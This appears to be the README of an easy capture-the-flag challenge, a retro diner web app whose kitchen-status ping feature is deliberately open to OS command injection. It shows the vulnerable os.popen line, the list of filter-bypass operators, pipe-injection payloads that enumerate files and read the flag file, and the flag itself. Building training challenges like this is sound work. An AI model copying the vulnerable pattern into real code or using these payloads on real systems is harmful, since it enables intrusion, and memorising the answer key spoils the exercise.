# Shell Shock Diner 🍔

> A retro 80s-themed CTF challenge featuring OS Command Injection

![Category](https://img.shields.io/badge/Category-Web%20Exploitation-blue)
![Difficulty](https://img.shields.io/badge/Difficulty-Easy-green)
![Platform](https://img.shields.io/badge/Platform-DUNGEON-purple)

## Challenge Overview

**Byte's Diner** is a retro 80s-themed burger joint that's actually a front for a cybercriminal gang called "The Greasy Spoons." The owner is a disgraced developer nicknamed "Bobby Tables." The ordering system has a "Kitchen Status" feature that pings kitchen stations - but it's vulnerable to command injection.

## Quick Stats

| Property | Value |
|----------|-------|
| Name | Shell Shock Diner |
| Category | Web Exploitation (OS Command Injection) |
| Difficulty | Easy |
| Port | 80 |
| Flag Location | `/opt/secret/evidence.txt` |

## Deployment

### Docker Build
```bash
docker build -t shell_shock_diner .
docker run -d -p 80:80 shell_shock_diner
```

### DUNGEON Platform Settings
- **Image Tag:** shell_shock_diner
- **Port:** 80
- **Duration:** 30 minutes
- **CPU:** 256
- **Memory:** 512 MB
- **Flag Type:** Static

## Technical Details

### Stack
- Python 3.11
- Flask 3.0
- Single container deployment

### Vulnerability
The `/status` endpoint accepts a `station` parameter and executes:
```python
os.popen(f"ping -c 1 {station}")
```

### Security Filter (Intentionally Weak)
- **Blocked:** Semicolons (`;`)
- **Allowed (bypasses):**
  - Pipe: `|`
  - OR: `||`
  - AND: `&&`
  - Command substitution: `$()`
  - Backticks: `` ` ``
  - Newline: `%0a`

## Pages

| Page | Route | Purpose |
|------|-------|---------|
| Home | `/` | Menu display, retro theme |
| Order | `/order` | Decoy/red herring (NOT vulnerable) |
| Kitchen Status | `/status` | **VULNERABLE ENDPOINT** |
| About | `/about` | Story with hints |

## Solution Path

1. Visit homepage, explore the site
2. Find Kitchen Status page (`/status`)
3. Enter "grill" - see ping output
4. Try `grill; ls` - blocked
5. Try `grill | ls` - works!
6. Run `grill | ls /opt/secret`
7. Run `grill | cat /opt/secret/evidence.txt`
8. Get flag: `EXPLOIT3RS{c0mm4nd_1nj3ct10n_0rd3r_up_2024}`

## Example Payloads

```bash
# Basic enumeration
grill | id
grill | whoami
grill | ls -la

# Find the flag
grill | ls /opt
grill | ls /opt/secret

# Capture the flag
grill | cat /opt/secret/evidence.txt
```

## File Structure

```
shell-shock-diner/
├── Dockerfile
├── requirements.txt
├── start.sh
├── app.py
├── templates/
│   ├── base.html
│   ├── index.html
│   ├── order.html
│   ├── status.html
│   └── about.html
└── static/
    ├── css/
    │   └── style.css
    └── js/
        └── main.js
```

## Design

- **Theme:** Retro 80s diner
- **Color Palette:**
  - Neon Pink: `#ff00ff`
  - Cyan: `#00ffff`
  - Purple: `#9b59b6`
  - Dark Background: `#1a1a2e`
- **Fonts:**
  - Headings: "Press Start 2P"
  - Terminal: "VT323"
- **Effects:** CRT scanlines, neon glow, glitch animations

## Testing Checklist

- [ ] Homepage loads with all menu items
- [ ] Order page accepts input (decoy works)
- [ ] Status page shows ping output for valid stations
- [ ] Semicolon injection is blocked with custom message
- [ ] Pipe injection works: `grill | id`
- [ ] Can enumerate filesystem: `grill | ls /`
- [ ] Can read flag: `grill | cat /opt/secret/evidence.txt`
- [ ] UI looks good on mobile
- [ ] Docker builds and runs on port 80

## Credits

Created for the **Exploit3rs DUNGEON** CTF platform.

---

*"Where every byte counts"* 🍔
